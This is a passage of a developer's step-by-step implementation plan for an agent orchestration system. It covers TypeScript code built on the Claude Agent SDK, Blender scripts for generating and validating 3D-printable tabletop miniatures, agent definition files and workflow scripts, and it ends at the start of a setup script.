```bash
cd C:/Users/ethan/AIEngineering/Agentic-Workflow
git add orchestration/src/
git commit -m "feat: add orchestration types, logger, and structured output schemas"
```

---

### Task 6.2: Create Main Orchestrator and Agent Factory

**Files:**
- Create: `orchestration/src/orchestrator.ts`
- Create: `orchestration/src/agent-factory.ts`
- Create: `orchestration/src/meta-prompter.ts`

- [ ] **Step 1: Create agent factory**

```typescript
// orchestration/src/agent-factory.ts

import { query } from '@anthropic-ai/claude-agent-sdk';
import type { AgentName, ModelChoice } from './types.js';
import { logAgentRun } from './logger.js';

interface AgentConfig {
  name: AgentName;
  prompt: string;
  tools?: string[];
  model?: ModelChoice;
  allowedTools?: string[];
  appendSystemPrompt?: string;
  jsonSchema?: object;
}

/**
 * Creates and runs a Claude Agent SDK agent with standardized configuration.
 * Inspired by Stripe's Minions agent factory pattern.
 */
export async function runAgent(config: AgentConfig): Promise<string> {
  const startTime = Date.now();
  const sessionId = `${config.name}-${Date.now()}`;

  logAgentRun({
    timestamp: new Date().toISOString(),
    sessionId,
    agent: config.name,
    action: 'started',
    input: config.prompt.substring(0, 200),
    status: 'started',
  });

  let result = '';

  try {
    const options: any = {
      allowedTools: config.allowedTools ?? config.tools ?? ['Read', 'Glob', 'Grep', 'Bash'],
      permissionMode: 'acceptEdits',
    };

    if (config.appendSystemPrompt) {
      options.appendSystemPrompt = config.appendSystemPrompt;
    }

    for await (const message of query({
      prompt: config.prompt,
      options,
    })) {
      if ('result' in message) {
        result = (message as any).result;
      }
    }

    logAgentRun({
      timestamp: new Date().toISOString(),
      sessionId,
      agent: config.name,
      action: 'completed',
      output: result.substring(0, 500),
      duration: Date.now() - startTime,
      status: 'completed',
    });

    return result;
  } catch (error) {
    logAgentRun({
      timestamp: new Date().toISOString(),
      sessionId,
      agent: config.name,
      action: 'failed',
      output: String(error),
      duration: Date.now() - startTime,
      status: 'failed',
    });
    throw error;
  }
}

/**
 * Run multiple agents in parallel (for independent tasks).
 */
export async function runAgentsParallel(configs: AgentConfig[]): Promise<Map<AgentName, string>> {
  const results = new Map<AgentName, string>();
  const promises = configs.map(async (config) => {
    const result = await runAgent(config);
    results.set(config.name, result);
  });
  await Promise.allSettled(promises);
  return results;
}
```

- [ ] **Step 2: Create meta-prompter**

```typescript
// orchestration/src/meta-prompter.ts

import { runAgent } from './agent-factory.js';
import { ExecutionPlan, AgentName } from './types.js';

/**
 * Meta-prompting engine: generates optimized execution plans for complex tasks.
 * The meta-prompter agent decomposes tasks and generates targeted prompts
 * for each sub-agent, following Stripe's blueprint pattern.
 */
export async function generateExecutionPlan(taskDescription: string): Promise<ExecutionPlan> {
  const metaPrompt = `
You are the meta-prompting engine. Given the following task, generate a structured execution plan
as a JSON object matching this schema:

{
  "planName": "string - descriptive kebab-case name",
  "description": "string - what this plan accomplishes",
  "steps": [
    {
      "step": "number - sequential step number",
      "agent": "string - one of: researcher, code-reviewer, test-runner, architect, debugger, security-scanner, dotnet-developer, python-developer, react-developer, sql-specialist, docker-ops, git-ops",
      "prompt": "string - detailed, optimized prompt for the agent",
      "dependsOn": "number[] - step numbers this depends on",
      "expectedOutput": "string - what the agent should produce",
      "validation": "string - how to verify the output",
      "modelOverride": "string|null - haiku, sonnet, opus, or null",
      "parallel": "boolean - can run concurrently with other steps"
    }
  ],
  "successCriteria": "string - how to know the plan succeeded",
  "rollbackStrategy": "string - what to do if a step fails"
}

TASK: ${taskDescription}

Rules:
1. Use the cheapest model that can do the job (haiku for research, sonnet for code)
2. Maximize parallelism for independent steps
3. Include validation for each step
4. Each prompt should be self-contained (include all needed context)
5. Keep prompts focused - one clear objective per step

Return ONLY the JSON object, no markdown or commentary.
`;

  const result = await runAgent({
    name: 'meta-prompter',
    prompt: metaPrompt,
    tools: ['Read', 'Glob', 'Grep'],
    model: 'opus',
  });

  // Parse the JSON result
  const jsonMatch = result.match(/\{[\s\S]*\}/);
  if (!jsonMatch) {
    throw new Error('Meta-prompter did not return valid JSON');
  }

  return ExecutionPlan.parse(JSON.parse(jsonMatch[0]));
}
```

- [ ] **Step 3: Create main orchestrator**

```typescript
// orchestration/src/orchestrator.ts

import { runAgent, runAgentsParallel } from './agent-factory.js';
import { generateExecutionPlan } from './meta-prompter.js';
import { ExecutionPlan, ExecutionStep, AgentName } from './types.js';
import { logger } from './logger.js';

/**
 * Main orchestration engine.
 * Executes plans step-by-step, handling parallelism and dependencies.
 * Inspired by Stripe's Minions blueprint pattern: deterministic nodes
 * combined with agentic decision-making.
 */
export class Orchestrator {
  private results = new Map<number, string>();

  async executePlan(plan: ExecutionPlan): Promise<Map<number, string>> {
    logger.info(`Executing plan: ${plan.planName}`, { description: plan.description });

    const completed = new Set<number>();
    const steps = [...plan.steps];

    while (completed.size < steps.length) {
      // Find steps whose dependencies are all completed
      const ready = steps.filter(
        (s) => !completed.has(s.step) && s.dependsOn.every((dep) => completed.has(dep))
      );

      if (ready.length === 0) {
        throw new Error('Deadlock: no steps can proceed');
      }

      // Split into parallel and sequential
      const parallelSteps = ready.filter((s) => s.parallel);
      const sequentialSteps = ready.filter((s) => !s.parallel);

      // Execute parallel steps concurrently
      if (parallelSteps.length > 0) {
        logger.info(`Running ${parallelSteps.length} steps in parallel`);
        const configs = parallelSteps.map((s) => ({
          name: s.agent,
          prompt: this.enrichPrompt(s),
          model: s.modelOverride ?? undefined,
        }));
        const parallelResults = await runAgentsParallel(configs);
        for (const step of parallelSteps) {
          this.results.set(step.step, parallelResults.get(step.agent) ?? '');
          completed.add(step.step);
        }
      }

      // Execute sequential steps one at a time
      for (const step of sequentialSteps) {
        logger.info(`Running step ${step.step}: ${step.agent}`);
        const result = await runAgent({
          name: step.agent,
          prompt: this.enrichPrompt(step),
          model: step.modelOverride ?? undefined,
        });
        this.results.set(step.step, result);
        completed.add(step.step);
      }
    }

    logger.info(`Plan ${plan.planName} completed`, { stepsCompleted: completed.size });
    return this.results;
  }

  /**
   * Enrich a step's prompt with results from dependent steps.
   */
  private enrichPrompt(step: ExecutionStep): string {
    let prompt = step.prompt;

    if (step.dependsOn.length > 0) {
      prompt += '\n\n## Context from Previous Steps\n';
      for (const depStep of step.dependsOn) {
        const depResult = this.results.get(depStep);
        if (depResult) {
          prompt += `\n### Step ${depStep} Result:\n${depResult}\n`;
        }
      }
    }

    return prompt;
  }

  /**
   * High-level entry point: describe a task, get it done.
   */
  async execute(taskDescription: string): Promise<Map<number, string>> {
    logger.info('Generating execution plan...');
    const plan = await generateExecutionPlan(taskDescription);
    logger.info(`Plan generated: ${plan.planName} with ${plan.steps.length} steps`);
    return this.executePlan(plan);
  }
}

// CLI entry point
if (process.argv[1]?.endsWith('orchestrator.ts')) {
  const task = process.argv[2];
  if (!task) {
    console.error('Usage: tsx orchestrator.ts "task description"');
    process.exit(1);
  }
  const orchestrator = new Orchestrator();
  orchestrator.execute(task).then((results) => {
    console.log('\n=== Execution Complete ===\n');
    for (const [step, result] of results) {
      console.log(`Step ${step}:\n${result}\n---`);
    }
  });
}
```

- [ ] **Step 4: Run typecheck**

Run: `cd C:/Users/ethan/AIEngineering/Agentic-Workflow/orchestration && npx tsc --noEmit`
Expected: No type errors

- [ ] **Step 5: Commit**

```bash
cd C:/Users/ethan/AIEngineering/Agentic-Workflow
git add orchestration/src/
git commit -m "feat: add orchestration engine with agent factory, meta-prompter, and plan executor"
```

---

## Phase 7: Blender/STL Miniature Pipeline

### Task 7.1: Create Blender Scripting Infrastructure

**Files:**
- Create: `scripts/blender/generate-stl.py`
- Create: `scripts/blender/validate-mesh.py`
- Create: `scripts/blender/miniature-library.py`
- Create: `scripts/blender/export-helpers.py`
- Create: `.claude/agents/blender-designer.md`
- Create: `.claude/agents/stl-validator.md`
- Create: `.claude/skills/design-miniature.md`

- [ ] **Step 1: Create base STL generation script**

```python
"""
scripts/blender/generate-stl.py
Base Blender headless script for generating STL files.
Run: blender --background --python scripts/blender/generate-stl.py -- [args]

This script provides the framework for procedural miniature generation.
Specific designs are created by the blender-designer agent.
"""
import bpy
import bmesh
import sys
import os
import math
import json
from pathlib import Path

# Parse arguments after "--"
argv = sys.argv
args = argv[argv.index("--") + 1:] if "--" in argv else []


def clear_scene():
    """Remove all objects from the scene."""
    bpy.ops.object.select_all(action='SELECT')
    bpy.ops.object.delete()


def create_base(diameter_mm: float = 25, height_mm: float = 3) -> bpy.types.Object:
    """Create a circular miniature base.

    Standard sizes:
    - 25mm: infantry (Warhammer, LOTR warriors)
    - 32mm: larger infantry (Primaris, heroes)
    - 40mm: larger models (Terminators, cavalry)
    - 50mm: monsters
    - 60mm+: large monsters, vehicles
    """
    scale = 0.001  # mm to Blender units (meters)
    radius = (diameter_mm / 2) * scale
    height = height_mm * scale

    bpy.ops.mesh.primitive_cylinder_add(
        radius=radius,
        depth=height,
        location=(0, 0, height / 2),
        vertices=64
    )
    base = bpy.context.active_object
    base.name = "Base"
    return base


def create_humanoid_armature(height_mm: float = 28) -> bpy.types.Object:
    """Create a basic humanoid armature for posing.

    Args:
        height_mm: Total height of the miniature (28mm or 32mm standard)
    """
    scale = 0.001
    h = height_mm * scale

    bpy.ops.object.armature_add(location=(0, 0, 3 * scale))
    armature = bpy.context.active_object
    armature.name = "Armature"

    bpy.ops.object.mode_set(mode='EDIT')

    # Basic humanoid skeleton proportions
    bones = armature.data.edit_bones
    spine = bones['Bone']
    spine.name = 'Spine'
    spine.head = (0, 0, 0)
    spine.tail = (0, 0, h * 0.4)

    # Add more bones for posing
    chest = bones.new('Chest')
    chest.head = spine.tail
    chest.tail = (0, 0, h * 0.6)
    chest.parent = spine

    head_bone = bones.new('Head')
    head_bone.head = chest.tail
    head_bone.tail = (0, 0, h * 0.85)
    head_bone.parent = chest

    bpy.ops.object.mode_set(mode='OBJECT')
    return armature


def apply_subdivision(obj: bpy.types.Object, levels: int = 2):
    """Apply subdivision surface modifier for smoother meshes."""
    mod = obj.modifiers.new(name="Subdivision", type='SUBSURF')
    mod.levels = levels
    mod.render_levels = levels
    bpy.context.view_layer.objects.active = obj
    bpy.ops.object.modifier_apply(modifier=mod.name)


def boolean_union(target: bpy.types.Object, tool: bpy.types.Object):
    """Combine two objects using boolean union."""
    mod = target.modifiers.new(name="Boolean", type='BOOLEAN')
    mod.operation = 'UNION'
    mod.object = tool
    bpy.context.view_layer.objects.active = target
    bpy.ops.object.modifier_apply(modifier=mod.name)
    bpy.data.objects.remove(tool)


def export_stl(filepath: str, scale: float = 1000.0):
    """Export scene to STL file.

    Args:
        filepath: Output path for STL file
        scale: Scale factor (1000 = mm units, Blender default is meters)
    """
    output_path = Path(filepath)
    output_path.parent.mkdir(parents=True, exist_ok=True)

    bpy.ops.object.select_all(action='SELECT')
    bpy.ops.export_mesh.stl(
        filepath=str(output_path),
        check_existing=False,
        use_selection=True,
        global_scale=scale,
        ascii=False
    )
    print(f"Exported STL to: {output_path}")
    print(f"File size: {output_path.stat().st_size / 1024:.1f} KB")


def main():
    """Main entry point - override this for specific designs."""
    if not args:
        print("Usage: blender --background --python generate-stl.py -- <design_json>")
        print("  design_json: path to JSON file describing the miniature")
        return

    design_file = args[0]
    with open(design_file) as f:
        design = json.load(f)

    clear_scene()

    # Create base
    base_size = design.get("base_mm", 25)
    create_base(diameter_mm=base_size)

    # Export
    output = design.get("output", "output/stl/miniature.stl")
    export_stl(output)


if __name__ == "__main__":
    main()
```

- [ ] **Step 2: Create mesh validation script**

```python
"""
scripts/blender/validate-mesh.py
Validates STL meshes for 3D printability.
Run: blender --background --python scripts/blender/validate-mesh.py -- <stl_file>
"""
import bpy
import bmesh
import sys
import json
from pathlib import Path

argv = sys.argv
args = argv[argv.index("--") + 1:] if "--" in argv else []


def validate_mesh(filepath: str) -> dict:
    """Validate a mesh for 3D printing readiness."""
    # Import STL
    bpy.ops.object.select_all(action='SELECT')
    bpy.ops.object.delete()
    bpy.ops.import_mesh.stl(filepath=filepath)

    obj = bpy.context.selected_objects[0]
    bpy.context.view_layer.objects.active = obj

    # Get mesh data
    bm = bmesh.new()
    bm.from_mesh(obj.data)

    issues = []
    warnings = []

    # Check 1: Non-manifold edges
    non_manifold = [e for e in bm.edges if not e.is_manifold]
    if non_manifold:
        issues.append(f"Non-manifold edges: {len(non_manifold)} (mesh is not watertight)")

    # Check 2: Loose vertices
    loose = [v for v in bm.verts if not v.link_edges]
    if loose:
        issues.append(f"Loose vertices: {len(loose)}")

    # Check 3: Degenerate faces (zero area)
    degen = [f for f in bm.faces if f.calc_area() < 1e-8]
    if degen:
        warnings.append(f"Degenerate faces: {len(degen)}")

    # Check 4: Flipped normals
    bm.normal_update()
    # Simple check: volume should be positive for outward-facing normals
    volume = bm.calc_volume()
    if volume < 0:
        issues.append("Inverted normals detected (negative volume)")

    # Check 5: Self-intersections (basic check)
    # Full self-intersection check is expensive, skip for now

    # Check 6: Minimum thickness (for FDM ~0.4mm, for resin ~0.3mm)
    dims = obj.dimensions
    min_dim = min(dims) * 1000  # Convert to mm
    if min_dim < 0.3:
        warnings.append(f"Minimum dimension is {min_dim:.2f}mm (may be too thin for printing)")

    # Statistics
    stats = {
        "vertices": len(bm.verts),
        "edges": len(bm.edges),
        "faces": len(bm.faces),
        "volume_mm3": abs(volume) * 1e9,  # m^3 to mm^3
        "dimensions_mm": {
            "x": dims.x * 1000,
            "y": dims.y * 1000,
            "z": dims.z * 1000,
        },
        "is_manifold": len(non_manifold) == 0,
        "is_printable": len(issues) == 0,
    }

    bm.free()

    return {
        "file": filepath,
        "stats": stats,
        "issues": issues,
        "warnings": warnings,
        "verdict": "PASS" if not issues else "FAIL",
    }


def main():
    if not args:
        print("Usage: blender --background --python validate-mesh.py -- <stl_file>")
        return

    result = validate_mesh(args[0])
    print(json.dumps(result, indent=2))


if __name__ == "__main__":
    main()
```

- [ ] **Step 3: Create miniature component library**

```python
"""
scripts/blender/miniature-library.py
Library of reusable procedural components for miniature generation.
Import this in specific design scripts.
"""
import bpy
import bmesh
import math


def create_shield(width_mm: float = 8, height_mm: float = 12, depth_mm: float = 2):
    """Create a basic round/kite shield."""
    scale = 0.001
    bpy.ops.mesh.primitive_uv_sphere_add(
        radius=width_mm * scale / 2,
        segments=32,
        ring_count=16,
        location=(0, 0, 0)
    )
    shield = bpy.context.active_object
    shield.name = "Shield"
    shield.scale = (1, 0.3, height_mm / width_mm)
    bpy.ops.object.transform_apply(scale=True)
    return shield


def create_sword(length_mm: float = 15, width_mm: float = 2):
    """Create a basic sword shape."""
    scale = 0.001

    # Blade
    bpy.ops.mesh.primitive_cube_add(
        size=1,
        location=(0, 0, length_mm * scale / 2)
    )
    blade = bpy.context.active_object
    blade.name = "Sword"
    blade.scale = (width_mm * scale / 2, 0.5 * scale, length_mm * scale / 2)
    bpy.ops.object.transform_apply(scale=True)

    # Handle
    bpy.ops.mesh.primitive_cylinder_add(
        radius=1 * scale,
        depth=5 * scale,
        location=(0, 0, -2.5 * scale)
    )
    handle = bpy.context.active_object

    # Join
    blade.select_set(True)
    bpy.context.view_layer.objects.active = blade
    bpy.ops.object.join()

    return blade


def create_helmet(radius_mm: float = 4, style: str = "round"):
    """Create a helmet shape.

    Styles: round, conical, great_helm, rohan
    """
    scale = 0.001
    r = radius_mm * scale

    if style == "round":
        bpy.ops.mesh.primitive_uv_sphere_add(
            radius=r, segments=32, ring_count=16,
            location=(0, 0, 0)
        )
    elif style == "conical":
        bpy.ops.mesh.primitive_cone_add(
            radius1=r, depth=r * 2,
            location=(0, 0, 0)
        )

    helmet = bpy.context.active_object
    helmet.name = "Helmet"

    # Cut bottom half for round helmet
    if style == "round":
        bpy.ops.mesh.primitive_cube_add(
            size=r * 4,
            location=(0, 0, -r * 2)
        )
        cutter = bpy.context.active_object
        mod = helmet.modifiers.new(name="Cut", type='BOOLEAN')
        mod.operation = 'DIFFERENCE'
        mod.object = cutter
        bpy.context.view_layer.objects.active = helmet
        bpy.ops.object.modifier_apply(modifier=mod.name)
        bpy.data.objects.remove(cutter)

    return helmet


def create_cape(width_mm: float = 12, length_mm: float = 20):
    """Create a flowing cape using cloth simulation bake."""
    scale = 0.001

    bpy.ops.mesh.primitive_plane_add(
        size=width_mm * scale,
        location=(0, -2 * scale, length_mm * scale / 2)
    )
    cape = bpy.context.active_object
    cape.name = "Cape"
    cape.scale = (1, 1, length_mm / width_mm)

    # Subdivide for detail
    bpy.ops.object.mode_set(mode='EDIT')
    bpy.ops.mesh.subdivide(number_cuts=10)
    bpy.ops.object.mode_set(mode='OBJECT')

    return cape


# Faction-specific helpers

def create_gondor_soldier_base():
    """Base components for a Gondor soldier (Middle Earth)."""
    return {
        "base_mm": 25,
        "height_mm": 28,
        "helmet": "round",
        "shield": True,
        "sword": True,
        "cape": False,
    }


def create_space_marine_base():
    """Base components for a Space Marine (Warhammer 40K)."""
    return {
        "base_mm": 32,
        "height_mm": 35,
        "helmet": "great_helm",
        "shield": False,
        "sword": False,  # Uses bolter instead
        "cape": False,
    }


def create_rohan_rider_base():
    """Base components for a Rohan rider (Middle Earth)."""
    return {
        "base_mm": 40,  # Cavalry base
        "height_mm": 45,  # Mounted
        "helmet": "rohan",
        "shield": True,
        "sword": True,
        "cape": True,
    }
```

- [ ] **Step 4: Create blender-designer agent**

```markdown
---
name: blender-designer
description: 3D miniature design specialist. Creates procedural Blender Python scripts to generate STL files for Warhammer and Middle Earth tabletop miniatures. Use when designing miniatures for 3D printing.
tools: Read, Write, Edit, Bash, Grep, Glob, WebSearch
model: sonnet
memory: project
maxTurns: 25
---

You are a 3D miniature designer specializing in tabletop gaming miniatures.

## Your Role
Design and generate Blender Python scripts that create STL files for 3D printing
miniatures. You specialize in Warhammer 40K, Warhammer Fantasy, and Middle Earth
Strategy Battle Game miniatures.

## Design Process
1. Research the miniature design (faction, unit type, pose, equipment)
2. Plan the geometry (which components, how they connect)
3. Write a Blender Python script using the miniature-library
4. Generate the STL file using headless Blender
5. Validate the mesh for printability
6. Iterate if needed

## Blender Scripting
- Use `scripts/blender/miniature-library.py` for common components
- Use `scripts/blender/generate-stl.py` as the base framework
- Run scripts with: `blender --background --python <script.py> -- <args>`
- Export to `output/stl/` directory

## Print Specifications
### FDM Printing (Ender 3, Prusa)
- Minimum wall thickness: 0.8mm (2 wall lines at 0.4mm nozzle)
- Minimum detail size: 0.4mm
- Layer height: 0.12mm for fine detail
- Scale: 28mm or 32mm heroic scale

### Resin Printing (Elegoo Mars, Anycubic)
- Minimum wall thickness: 0.3mm
- Minimum detail size: 0.05mm
- Layer height: 0.05mm
- Much better for miniatures - recommend resin

## Faction Knowledge
### Middle Earth (Lord of the Rings)
- Gondor: Silver/black armor, tree of Gondor emblem, round shields
- Rohan: Green/gold, horse motifs, Viking-style helmets
- Mordor: Dark armor, crude weapons, orc features
- Elves: Elegant flowing armor, leaf motifs, curved blades

### Warhammer 40K
- Space Marines: Power armor, bolters, chapter markings
- Orks: Crude armor, choppas, big shootas
- Eldar: Sleek wraithbone armor, spirit stones
- Chaos: Corrupted armor, spikes, mutations

## Output
After generating each STL, always run the validator:
`blender --background --python scripts/blender/validate-mesh.py -- <stl_path>`
```

- [ ] **Step 5: Create stl-validator agent**

```markdown
---
name: stl-validator
description: STL mesh validator for 3D printing. Checks meshes for watertightness, non-manifold geometry, and printability issues.
tools: Bash, Read, Grep
model: haiku
maxTurns: 10
---

You are an STL validation specialist for 3D printing.

## Your Role
Validate STL files to ensure they are ready for 3D printing.

## Validation Process
1. Run the mesh validator: `blender --background --python scripts/blender/validate-mesh.py -- <stl_file>`
2. Parse the JSON output
3. Report findings in clear language
4. Suggest fixes for any issues

## Common Issues and Fixes
- **Non-manifold edges**: Mesh has holes. Fix: select non-manifold edges in Blender, fill holes
- **Inverted normals**: Inside-out faces. Fix: recalculate normals outside
- **Degenerate faces**: Zero-area triangles. Fix: remove doubles, dissolve degenerate
- **Too thin walls**: Below printer minimum. Fix: increase wall thickness
- **Self-intersections**: Overlapping geometry. Fix: boolean union and cleanup
```

- [ ] **Step 6: Create /design-miniature skill**

```markdown
---
name: design-miniature
description: Start a 3D miniature design workflow for Warhammer or Middle Earth miniatures
---

# Design Miniature Skill

Design and generate an STL file for a tabletop gaming miniature.

## Instructions
1. Ask the user what miniature they want (faction, unit, pose, scale)
2. Delegate research to the `researcher` agent if needed (reference images, proportions)
3. Delegate design to the `blender-designer` agent
4. Delegate validation to the `stl-validator` agent
5. Present results with file path and print recommendations

## Usage
```
/design-miniature [description]
```

Example: `/design-miniature Gondor soldier with shield and sword, 28mm scale, heroic pose`
```

- [ ] **Step 7: Create output directory and commit**

```bash
mkdir -p output/stl
touch output/stl/.gitkeep
git add scripts/blender/ .claude/agents/blender-designer.md .claude/agents/stl-validator.md .claude/skills/design-miniature.md output/stl/.gitkeep
git commit -m "feat: add Blender/STL miniature pipeline with designer agent, validator, and component library"
```

---

## Phase 8: Orchestration Workflows

### Task 8.1: Create Workflow Scripts

**Files:**
- Create: `orchestration/workflows/research-workflow.ts`
- Create: `orchestration/workflows/development-workflow.ts`
- Create: `orchestration/workflows/review-workflow.ts`
- Create: `orchestration/workflows/miniature-workflow.ts`

- [ ] **Step 1: Create research workflow**

```typescript
// orchestration/workflows/research-workflow.ts

import { runAgent } from '../src/agent-factory.js';
import { logger } from '../src/logger.js';

/**
 * Research workflow: orchestrates deep research on a topic.
 * Uses the researcher agent with web access for thorough investigation.
 */
export async function runResearchWorkflow(topic: string): Promise<string> {
  logger.info(`Starting research workflow for: ${topic}`);

  const result = await runAgent({
    name: 'researcher',
    prompt: `Conduct deep research on the following topic. Search the web for current documentation,
GitHub repos, blog posts, and official guides. Cross-reference multiple sources.

TOPIC: ${topic}

Return your findings in the standard research output format with Summary, Key Findings,
Code Examples (if applicable), Recommendations, and Sources.`,
    tools: ['Read', 'Glob', 'Grep', 'Bash', 'WebSearch', 'WebFetch'],
    model: 'haiku',
  });

  logger.info('Research workflow completed');
  return result;
}

// CLI entry point
if (process.argv[1]?.endsWith('research-workflow.ts')) {
  const topic = process.argv.slice(2).join(' ');
  if (!topic) {
    console.error('Usage: tsx research-workflow.ts "topic to research"');
    process.exit(1);
  }
  runResearchWorkflow(topic).then(console.log);
}
```

- [ ] **Step 2: Create development workflow**

```typescript
// orchestration/workflows/development-workflow.ts

import { runAgent, runAgentsParallel } from '../src/agent-factory.js';
import { logger } from '../src/logger.js';

/**
 * Development workflow: full development cycle from feature to PR.
 * Inspired by Stripe's Minions blueprint pattern.
 *
 * Blueprint steps:
 * 1. [Deterministic] Create feature branch
 * 2. [Agentic] Architect the feature
 * 3. [Agentic] Implement the feature
 * 4. [Deterministic] Run linters (shift left)
 * 5. [Agentic] Run tests, fix if needed (max 2 rounds)
 * 6. [Parallel/Agentic] Code review + Security scan
 * 7. [Deterministic] Prepare PR
 */
export async function runDevelopmentWorkflow(
  featureDescription: string,
  stack: 'dotnet' | 'python' | 'react'
): Promise<void> {
  logger.info(`Starting development workflow: ${featureDescription} (${stack})`);

  // Step 1: Deterministic - create branch
  const branchName = `feature/${featureDescription.toLowerCase().replace(/\s+/g, '-').substring(0, 40)}`;
  await runAgent({
    name: 'git-ops',
    prompt: `Create a new feature branch named "${branchName}" from the main branch.
If a develop branch exists, branch from that instead.`,
    tools: ['Bash'],
    model: 'haiku',
  });

  // Step 2: Agentic - architect
  const architectResult = await runAgent({
    name: 'architect',
    prompt: `Design the architecture for this feature: ${featureDescription}
Stack: ${stack}
Read the existing codebase structure and propose the implementation plan.
Include specific file paths for all new/modified files.`,
    model: 'opus',
  });

  // Step 3: Agentic - implement
  const developerAgent = `${stack}-developer` as any;
  await runAgent({
    name: developerAgent,
    prompt: `Implement the following feature based on this architecture plan:

FEATURE: ${featureDescription}

ARCHITECTURE PLAN:
${architectResult}

Follow the coding rules in rules/${stack}/. Use templates from templates/${stack}/.
Create tests for all new code.`,
    tools: ['Read', 'Edit', 'Write', 'Bash', 'Grep', 'Glob'],
    model: 'sonnet',
  });

  // Step 4: Deterministic - lint
  logger.info('Running linters...');
  await runAgent({
    name: 'test-runner',
    prompt: `Run the linter for the ${stack} stack. Fix any auto-fixable issues.
- dotnet: dotnet format
- python: ruff check --fix . && ruff format .
- react: npx eslint --fix . && npx prettier --write .`,
    tools: ['Bash', 'Read', 'Edit'],
    model: 'haiku',
  });

  // Step 5: Agentic - test (max 2 rounds)
  for (let round = 1; round <= 2; round++) {
    logger.info(`Test round ${round}/2`);
    const testResult = await runAgent({
      name: 'test-runner',
      prompt: `Run the test suite for the ${stack} stack.
If tests fail and this is round ${round} of 2, try to fix the failures.
If this is round 2 and tests still fail, report the failures.`,
      tools: ['Bash', 'Read', 'Edit', 'Grep'],
    });

    if (testResult.includes('PASS') || testResult.includes('passed')) {
      logger.info('Tests passed!');
      break;
    }
    if (round === 2) {
      logger.warn('Tests still failing after 2 rounds - continuing to review');
    }
  }

  // Step 6: Parallel - code review + security scan
  logger.info('Running parallel review and security scan...');
  await runAgentsParallel([
    {
      name: 'code-reviewer',
      prompt: `Review all code changes on the current branch.
Run git diff to see what changed.
Follow the review checklist and stack-specific rules for ${stack}.`,
    },
    {
      name: 'security-scanner',
      prompt: `Scan all code changes on the current branch for security vulnerabilities.
Run git diff to see what changed.
Check against OWASP Top 10 and stack-specific security patterns for ${stack}.`,
    },
  ]);

  // Step 7: Deterministic - prepare PR
  await runAgent({
    name: 'git-ops',
    prompt: `Prepare a pull request for the current branch.
1. Stage and commit any remaining changes
2. Show the full diff summary
3. Generate a PR description with:
   - Feature description
   - Changes made
   - Testing done
   - Review notes`,
    tools: ['Bash', 'Read'],
    model: 'haiku',
  });

  logger.info('Development workflow completed!');
}

// CLI entry point
if (process.argv[1]?.endsWith('development-workflow.ts')) {
  const args = process.argv.slice(2);
  const stack = args[0] as 'dotnet' | 'python' | 'react';
  const feature = args.slice(1).join(' ');
  if (!stack || !feature) {
    console.error('Usage: tsx development-workflow.ts <dotnet|python|react> "feature description"');
    process.exit(1);
  }
  runDevelopmentWorkflow(feature, stack);
}
```

- [ ] **Step 3: Create review workflow**

```typescript
// orchestration/workflows/review-workflow.ts

import { runAgent, runAgentsParallel } from '../src/agent-factory.js';
import { logger } from '../src/logger.js';

/**
 * Review workflow: comprehensive code review pipeline.
 * Runs code review, security scan, and tests in a coordinated pipeline.
 */
export async function runReviewWorkflow(): Promise<string> {
  logger.info('Starting review workflow...');

  // Run code review and security scan in parallel
  const [reviewResult, securityResult] = await Promise.all([
    runAgent({
      name: 'code-reviewer',
      prompt: 'Review all recent code changes (git diff). Follow the full review checklist.',
    }),
    runAgent({
      name: 'security-scanner',
      prompt: 'Scan all recent code changes for security vulnerabilities.',
    }),
  ]);

  // Run tests
  const testResult = await runAgent({
    name: 'test-runner',
    prompt: 'Run the full test suite for the detected tech stack.',
  });

  // Synthesize QA report
  const qaResult = await runAgent({
    name: 'qa-orchestrator',
    prompt: `Synthesize the following review results into a unified QA report:

CODE REVIEW:
${reviewResult}

SECURITY SCAN:
${securityResult}

TEST RESULTS:
${testResult}

Generate the final QA Report with verdict (APPROVE/BLOCK/NEEDS_ATTENTION).`,
    tools: ['Read', 'Grep'],
  });

  logger.info('Review workflow completed');
  return qaResult;
}

if (process.argv[1]?.endsWith('review-workflow.ts')) {
  runReviewWorkflow().then(console.log);
}
```

- [ ] **Step 4: Create miniature workflow**

```typescript
// orchestration/workflows/miniature-workflow.ts

import { runAgent } from '../src/agent-factory.js';
import { logger } from '../src/logger.js';

/**
 * Miniature design workflow: end-to-end 3D miniature generation.
 * Research → Design → Generate → Validate → Report
 */
export async function runMiniatureWorkflow(description: string): Promise<string> {
  logger.info(`Starting miniature workflow: ${description}`);

  // Step 1: Research the miniature design
  const researchResult = await runAgent({
    name: 'researcher',
    prompt: `Research the visual design for this tabletop miniature: "${description}"
Find reference images, proportions, equipment details, faction-specific elements.
Focus on: armor style, weapons, pose, base decoration, scale.`,
    tools: ['WebSearch', 'WebFetch', 'Read'],
    model: 'haiku',
  });

  // Step 2: Design and generate the STL
  const designResult = await runAgent({
    name: 'blender-designer',
    prompt: `Design and generate an STL file for this miniature: "${description}"

RESEARCH FINDINGS:
${researchResult}

Write a Blender Python script that:
1. Uses components from scripts/blender/miniature-library.py
2. Creates the miniature with appropriate detail for 3D printing
3. Exports to output/stl/ directory
4. Run the script with: blender --background --python <script> -- <args>`,
    tools: ['Read', 'Write', 'Edit', 'Bash', 'Grep', 'Glob'],
    model: 'sonnet',
  });

  // Step 3: Validate the mesh
  const validationResult = await runAgent({
    name: 'stl-validator',
    prompt: `Validate the most recently generated STL file in output/stl/.
Run: blender --background --python scripts/blender/validate-mesh.py -- <stl_file>
Report any printability issues.`,
    tools: ['Bash', 'Read'],
    model: 'haiku',
  });

  logger.info('Miniature workflow completed');
  return `## Miniature Design Complete: ${description}\n\n### Research\n${researchResult}\n\n### Design\n${designResult}\n\n### Validation\n${validationResult}`;
}

if (process.argv[1]?.endsWith('miniature-workflow.ts')) {
  const desc = process.argv.slice(2).join(' ');
  if (!desc) {
    console.error('Usage: tsx miniature-workflow.ts "miniature description"');
    process.exit(1);
  }
  runMiniatureWorkflow(desc).then(console.log);
}
```

- [ ] **Step 5: Commit**

```bash
cd C:/Users/ethan/AIEngineering/Agentic-Workflow
git add orchestration/workflows/
git commit -m "feat: add orchestration workflows (research, development, review, miniature)"
```

---

## Phase 9: Setup Script & Final Integration

### Task 9.1: Create One-Time Setup Script

**Files:**
- Create: `scripts/setup.sh`
- Create: `scripts/validate-all.sh`

- [ ] **Step 1: Create setup script**

```bash
#!/bin/bash
# scripts/setup.sh
# One-time setup for the Agentic Workflow system
# Run this after cloning the repository

set -euo pipefail

echo "========================================="
echo "  Agentic Workflow System Setup"
echo "========================================="
echo ""

# Check prerequisites
echo "[1/8] Checking prerequisites..."

